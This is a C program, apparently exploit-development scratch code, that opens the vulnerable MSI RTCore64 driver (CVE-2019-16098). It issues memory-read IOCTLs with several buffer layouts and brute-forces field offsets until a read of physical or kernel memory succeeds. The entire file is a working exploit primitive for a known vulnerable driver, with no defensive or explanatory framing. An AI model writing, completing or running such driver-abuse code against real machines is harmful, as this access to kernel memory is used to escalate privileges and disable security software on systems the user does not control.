#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#pragma comment(lib, "advapi32.lib")

/* The EXACT buffer from the MSI RTCore source (CVE-2019-16098).
 * The critical field is "Size" which tells the driver how many bytes to R/W.
 * Without Size=4, the driver reads 0 bytes. */
#pragma pack(push, 1)
typedef struct {
    ULONG32 Unknown1;       /* 0x00 */
    ULONG32 Unknown2;       /* 0x04 */
    ULONG64 Address;        /* 0x08 - physical address */
    ULONG32 ReadSize;       /* 0x10 - bytes to read (1, 2, 4) */
    ULONG32 Value;          /* 0x14 - value read/written */
    ULONG32 Unknown3;       /* 0x18 */
    ULONG32 Unknown4;       /* 0x1C */
} RTCORE_MEMORY;  /* 0x20 = 32 bytes */
#pragma pack(pop)

int main() {
    HANDLE h = CreateFileA("\\\\.\\RTCore64", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { printf("no device\n"); return 1; }

    /* Test with the exact 32-byte structure */
    printf("=== Exact CVE-2019-16098 buffer (32 bytes) ===\n");
    RTCORE_MEMORY buf = {0};
    buf.Address = 0x1000;
    buf.ReadSize = 4;
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(h, 0x80002048, &buf, sizeof buf, &buf, sizeof buf, &ret, NULL);
    printf("ok=%d err=%lu ret=%lu value=0x%08X\n", ok, GetLastError(), ret, buf.Value);

    /* Try with Address at offset 0 instead */
    printf("\n=== Address at offset 0, size at offset 8 (20 bytes) ===\n");
    struct { ULONG64 addr; ULONG32 size; ULONG32 value; ULONG32 pad[2]; } b2 = {0};
    b2.addr = 0x1000; b2.size = 4;
    ok = DeviceIoControl(h, 0x80002048, &b2, 20, &b2, 20, &ret, NULL);
    printf("ok=%d err=%lu ret=%lu value=0x%08X\n", ok, GetLastError(), ret, b2.value);

    /* Try JUST the right size: exactly 32 bytes */
    printf("\n=== Brute force field positions in 32 bytes ===\n");
    for (int addr_off = 0; addr_off <= 16; addr_off += 4) {
        for (int sz_off = addr_off + 8; sz_off <= 24; sz_off += 4) {
            uint8_t b[32] = {0};
            *(uint64_t*)(b + addr_off) = 0xFE000;  /* BIOS area - should have MZ? */
            *(uint32_t*)(b + sz_off) = 4;
            ok = DeviceIoControl(h, 0x80002048, b, 32, b, 32, &ret, NULL);
            if (ok) {
                printf("FOUND! addr@%d size@%d\n", addr_off, sz_off);
                for (int i = 0; i < 32; i += 4)
                    printf("  [%02X] 0x%08X\n", i, *(uint32_t*)(b + i));
                goto done;
            }
        }
    }
    printf("32-byte brute force: all failed\n");
done:
    CloseHandle(h);
    return 0;
}
